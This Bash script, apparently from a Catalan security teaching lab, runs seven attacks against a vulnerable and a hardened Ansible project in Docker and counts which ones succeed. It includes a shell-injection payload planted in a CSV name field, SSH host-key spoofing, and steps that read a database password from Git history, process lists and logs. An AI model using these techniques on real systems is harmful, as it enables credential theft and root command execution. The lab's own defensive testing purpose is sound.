#!/bin/bash
# ataca.sh vulnerable|segur — set atacs contra un projecte d'Ansible. Torna el nombre dels que funcionen. A l'equip amfitrió.
set -uo pipefail
cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." || exit 99
P=${1:?"Ús: ataca.sh vulnerable|segur"}
[[ $P == vulnerable || $P == segur ]] || exit 99
control() { docker compose exec -T control bash -c "$1" </dev/null; }
bd01() { docker compose exec -T bd01 bash -c "$1" </dev/null; }
desplega() { control "cd lab4-porpra/$P && ANSIBLE_CONFIG=\$PWD/ansible.cfg timeout 90 ansible-playbook desplega.yml -l $1 -e fitxer_altes=${2:-/curs/lab4-porpra/altes.csv} ${3:-}"; }
n=0
prova() { if [[ -n $2 ]]; then n=$((n + 1)); printf '  ROBAT   %s\n' "$1"; else printf '  aturat  %s\n' "$1"; fi; }

control lab4-porpra/prepara.sh || exit 98
CLAU=$(control "cd lab4-porpra/$P && ansible localhost -m ansible.builtin.debug -a var=clau_bd -e @vars/secrets.yml 2>/dev/null" | sed -n 's/.*clau_bd: *//p')
[[ -n $CLAU ]] || exit 97
bd01 'rm -f /etc/intranet.env /var/log/altes.txt /root/pwned'; control "rm -f /tmp/porpra-$P.log"
echo "== $P"

# 1. El repositori: un secret esborrat en un commit posterior continua a l'historial.
prova "1 · Llegir la contrasenya de l'historial de Git" "$(control "
  t=\$(mktemp -d); cp -r lab4-porpra/$P/. \$t; cd \$t; git init -q; git config user.email a@a; git config user.name a
  git add -A; git commit -qm inici; git rm -q --cached vars/secrets.yml; git commit -qm 'Trec el secret'
  git log -p --all | grep -F -- '$CLAU'; rm -rf \$t")"

# 2. Un usuari sense permisos mira la llista de processos mentre es desplega.
bd01 "runuser -u tafaner -- sh -c 'for i in \$(seq 1 120); do ps -eo args; sleep 0.25; done' >/tmp/processos.txt" &
sortida=$(desplega bd01 2>&1); codi=$?
wait
[[ $codi == 0 ]] || { echo "$sortida"; echo "El desplegament ha fallat"; exit 96; }
prova "2 · Veure-la a la llista de processos del servidor" "$(bd01 "grep -F -- '$CLAU' /tmp/processos.txt | head -n 1")"

# 3. El mateix usuari obre el fitxer de configuració.
prova "3 · Llegir-la del fitxer de configuració, sense ser root" "$(bd01 "runuser -u tafaner -- cat /etc/intranet.env 2>/dev/null | grep -F -- '$CLAU'")"

# 4 i 5. La sortida del playbook i el registre del node de control.
prova "4 · Veure-la a la pantalla de qui executa el playbook" "$(grep -F -- "$CLAU" <<<"$sortida" | head -n 1)"
prova "5 · Trobar-la al registre d'Ansible" "$(control "grep -F -- '$CLAU' /tmp/porpra-$P.log | head -n 1")"

# 6. Un nom escrit amb mala intenció al full d'altes.
control "printf 'usuari,nom\nmala,Mala \$(touch /root/pwned)\n' >/tmp/altes-mal.csv"
desplega bd01 /tmp/altes-mal.csv >/dev/null 2>&1
prova "6 · Executar ordres com a root amb un nom del full d'altes" "$(bd01 'ls /root/pwned 2>/dev/null')"

# 7. Un impostor: el servidor respon amb una altra clau.
docker compose exec -T bd02 bash -c 'mkdir -p /root/ssh-bo && cp -a /etc/ssh/ssh_host_* /root/ssh-bo/ && rm -f /etc/ssh/ssh_host_* && ssh-keygen -A >/dev/null && systemctl restart sshd; rm -f /etc/intranet.env' </dev/null
sleep 1
desplega bd02 >/dev/null 2>&1
prova "7 · Fer-se passar per un servidor i rebre el secret" "$(docker compose exec -T bd02 bash -c "grep -F -- '$CLAU' /etc/intranet.env 2>/dev/null" </dev/null)"
docker compose exec -T bd02 bash -c 'cp -a /root/ssh-bo/ssh_host_* /etc/ssh/ && rm -rf /root/ssh-bo && systemctl restart sshd' </dev/null

echo "== $n de 7 atacs funcionen contra «$P»"
exit "$n"
